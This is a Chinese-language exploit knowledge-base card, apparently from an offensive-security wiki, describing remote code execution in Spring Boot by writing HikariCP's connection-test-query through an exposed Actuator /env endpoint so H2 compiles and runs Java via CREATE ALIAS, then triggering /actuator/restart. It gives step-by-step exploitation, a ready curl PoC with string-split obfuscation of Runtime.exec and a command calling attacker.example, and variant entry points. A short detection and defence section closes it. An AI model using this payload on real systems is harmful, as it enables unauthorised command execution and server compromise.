---
id: web-java-framework-spring-actuator-env-hikari-connection-test-query-h2-alias-rce
title: Spring Boot Actuator env 改写 HikariCP connection-test-query：H2 CREATE ALIAS 编译 Java 执行命令
type: scenario
domain: web
path: web/java/framework/spring
technique: actuator-env-hikari-connection-test-query-h2-create-alias-rce
tags:
- java
- spring
- spring-boot
- actuator
- hikari
- h2
- create-alias
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V902
  verified_at: '2026-11-17T11:51:46+08:00'
  notes: 已对照原文全文与29张图片核对：payload 用 CONCAT 拆 Runtime.getRuntime().exec 与原文一致，入口为 spring.datasource.hikari.connection-test-query，触发为 /actuator/restart 后 Hikari 建连执行；图23 报 Function alias T5 already exists（h2-1.4.200，印证 HikariPool 执行 CREATE ALIAS），图24 为 restart 日志与 DNSlog 命中；原文标注影响版本未知，h2-1.4.200 仅为演示环境版本，未填写 affected_versions。与既有 spring.datasource.data + JPA 远程 SQL 卡为不同入口，非同一条链。未验证点：PoC 未本机执行。
url: /docs/web/java/framework/spring/web-java-framework-spring-actuator-env-hikari-connection-test-query-h2-alias-rce/
draft: false
kb_aliases:
- spring.datasource.hikari.connection-test-query
- HikariCP 连接测试查询 RCE
- Actuator env 改 H2 连接测试 SQL
- H2 CREATE ALIAS 连接池 RCE
---

## 一句话结论

Actuator 的 `/env` 可写、`/restart` 开启且应用使用 HikariCP + H2 时，把 `spring.datasource.hikari.connection-test-query` 改成 `CREATE ALIAS ... AS 'Java 源码'; CALL ...` 并触发重启；Hikari 建池时会对每个连接执行该“测试查询”，H2 把 Java 源码编译为数据库函数并执行，从而命令执行。原文标注影响版本未知。

## 原理

- **可控点**：`spring.datasource.hikari.connection-test-query` 是 HikariCP 的连接有效性检测 SQL，连接池初始化/获取连接时会执行；它属于普通 Spring 属性，Actuator `/env` 允许 POST 修改。
- **H2 的 CREATE ALIAS**：H2 支持 `CREATE ALIAS <名> AS '<Java 方法源码>'`，把字符串中的 Java 方法编译成类并注册为数据库函数，随后 `CALL <名>(...)` 即执行该方法；方法体可直接写 `Runtime.getRuntime().exec(...)`。
- **为什么一句 SQL 能同时完成注册与调用**：H2 允许在同一个 JDBC 执行串里用分号分隔多条语句（一次 execute 执行 `CREATE ALIAS ...; CALL ...`），Hikari 的测试查询走 JDBC Statement 执行，正好把两条都执行掉。
- **触发路径**：修改属性后调用 `/actuator/restart`（原文靶场 `management.endpoint.restart.enabled=true`、exposure 含 env/restart/refresh），应用重启后 Hikari 初始化连接池，执行 connection-test-query，编译并调用恶意 alias；即使不重启，任何新获取连接的请求也会触发。
- **原文的工程细节**：payload 用 `CONCAT('void ex(...){Runti','me.getRun','time().exe','c(...);}')` 把 `Runtime.getRuntime().exec` 拆段拼接；重复利用时报 `Function alias "T5" already exists`，需要换函数名（T5→T6）或先删除；Linux 与 Windows 的命令参数不同。
- **与 datasource.data 链的区别**：本链不依赖 JPA 数据源初始化器，也不需要托管远程 SQL 文件；但要求 HikariCP 为数据源实现且目标使用 H2 内存/文件库。

## 触发条件

- `/env`（1.x）或 `/actuator/env`（2.x）未授权可写；`/restart`（1.x）或 `/actuator/restart`（2.x）开启可访问（或存在其他会触发新数据库连接的请求）。
- 应用使用 HikariCP 且数据源为 H2（`h2-*.jar` 在 classpath，驱动可加载）。
- 目标未对 `spring.datasource.hikari.connection-test-query` 做限制或白名单。
- 原文未给出受影响版本区间；演示使用新版 H2（报错日志为 h2-1.4.200）。

## 利用步骤

1. 探测 `/env` 可写与 `/restart` 存在（GET `/restart` 返回 405 Method Not Allowed 也可佐证端点存在；原文用 shutdown 端点举例同一判定法）。
2. 从 `/env` 确认数据源为 H2 且连接池为 Hikari（`spring.datasource.driver-class-name=org.h2.Driver`、`spring.datasource.hikari.*`）。
3. 构造 JSON 写入 `spring.datasource.hikari.connection-test-query`，值为 `CREATE ALIAS T5 AS CONCAT(...);CALL T5('/bin/sh','-c','命令');`。
4. `POST /actuator/restart` 触发重启，Hikari 初始化时执行测试查询完成 RCE。
5. 验证命令副作用/DNSlog；失败时按报错调整：alias 已存在则改名（T5→T6）或先 `DROP ALIAS`；Windows 目标把命令改为 `cmd /c ...`。
6. 测试完成后恢复 connection-test-query 原值（通常为空）并再次重启，避免每次建连都重复执行。

## PoC

```bash
# 写入连接测试查询（2.x JSON；1.x 用表单 key=value）
curl -H "Content-Type: application/json" -X POST \
  -d '{"name":"spring.datasource.hikari.connection-test-query","value":"CREATE ALIAS T5 AS CONCAT('"'"'void ex(String m1,String m2,String m3)throws Exception{Runti'"'"','"'"'me.getRun'"'"','"'"'time().exe'"'"','"'"'c(new String[]{m1,m2,m3});}'"'"');CALL T5('"'"'/bin/sh'"'"','"'"'-c'"'"','"'"'curl attacker.example/dnslog'"'"');"}' \
  http://target/actuator/env

# 触发重启，Hikari 建池执行测试查询
curl -H "Content-Type: application/json" -X POST http://target/actuator/restart
```

注意：JSON 转义随客户端而定；原文使用命令文件 `cmd.json` 提交。重复执行会出现 `Function alias "T5" already exists`，需换名。

## 变体与关联

- 关联 [[web-java-framework-spring-actuator-restart-spring-datasource-data-h2-sql-rce]]：同为 Actuator env 写属性 + restart 触发 H2 `CREATE ALIAS` 的 RCE，但该卡入口是 `spring.datasource.data` 加载远程 SQL、依赖 JPA 初始化器；本卡入口是 HikariCP 连接测试查询、SQL 内联在属性里，环境与 PoC 均不同。
- 关联 [[web-java-component-h2-jre-only-create-alias-static-method-rce]]：`CREATE ALIAS` 编译 Java 的通用原理。
- 变体：其他连接池/驱动的“连接初始化 SQL”类配置也可作为类似入口，如 Druid 的 `connectionInitSqls`、JDBC URL 的 `INIT=`（H2）、`sessionVariables`（MySQL）等，取决于实现是否执行多语句与是否有权限。
- 变体：不重启时，可通过访问任意触发数据库查询的业务接口让连接池新建连接并执行测试查询。
- 边界：`/env` 只读或需认证、`/restart` 关闭、数据源非 H2、H2 版本禁止 `CREATE ALIAS` 或沙箱限制、连接池未配置测试查询覆盖时，该链不成立。

## 检测与防御

- 检测：`/env` 出现 `spring.datasource.hikari.connection-test-query` 写入且值含 `CREATE ALIAS`/`CALL`/`Runtime`；随后 `/restart` 与 H2 错误日志（如 `Function alias ... already exists`）；应用日志出现 H2 编译 Java 方法。
- 防御：Actuator env/restart 端点鉴权且默认不暴露；`spring.datasource.hikari.connection-test-query` 只允许固定简单 SQL（如 `SELECT 1`），由配置中心统一管理。
- 生产环境移除 H2 或限制其 `CREATE ALIAS` 能力；数据库使用最小权限账号。
- 对连接池配置变更与 H2 元数据变更做监控告警。
